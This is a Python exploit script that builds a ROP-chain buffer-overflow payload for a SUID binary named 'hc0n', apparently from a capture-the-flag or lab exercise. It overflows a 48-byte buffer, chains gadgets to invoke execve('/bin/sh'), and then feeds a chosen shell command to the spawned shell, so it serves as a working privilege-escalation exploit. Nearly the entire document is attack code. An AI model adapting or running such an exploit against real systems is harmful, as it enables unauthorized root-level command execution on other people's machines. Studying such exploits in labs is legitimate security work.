#!/usr/bin/env python3
"""Build stdin for the hc0n SUID binary from the instance under test.

Confirm all gadget addresses with objdump before use. This script is for the
non-PIE ELF identified in the guide; a rebuilt binary may use other offsets.
"""

import argparse
import struct
import sys
import time


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--command", default="id", help="shell command to run after execve('/bin/sh')"
    )
    parser.add_argument(
        "--delay", type=float, default=5.0,
        help="seconds between payload and command (default: 5)",
    )
    args = parser.parse_args()

    # 48-byte local buffer plus the saved RBP before the return address.
    payload = b"A" * 56
    payload += p64(0x40061F) + p64(59)  # pop rax; ret / execve syscall number
    payload += p64(0x400604) + p64(0x4006F8)  # pop rdi; ret / "/bin/sh"
    payload += p64(0x40060D) + p64(0)  # pop rsi; ret / argv = NULL
    payload += p64(0x400616) + p64(0)  # pop rdx; ret / envp = NULL
    payload += p64(0x4005FA)  # syscall; ret

    sys.stdout.buffer.write(payload + b"\n")
    sys.stdout.buffer.flush()
    # fgets() may prefetch bytes from a pipe. Let the target exec the shell
    # before sending commands, so they remain available to the new process.
    time.sleep(args.delay)
    sys.stdout.buffer.write(args.command.encode() + b"\nexit\n")


if __name__ == "__main__":
    main()
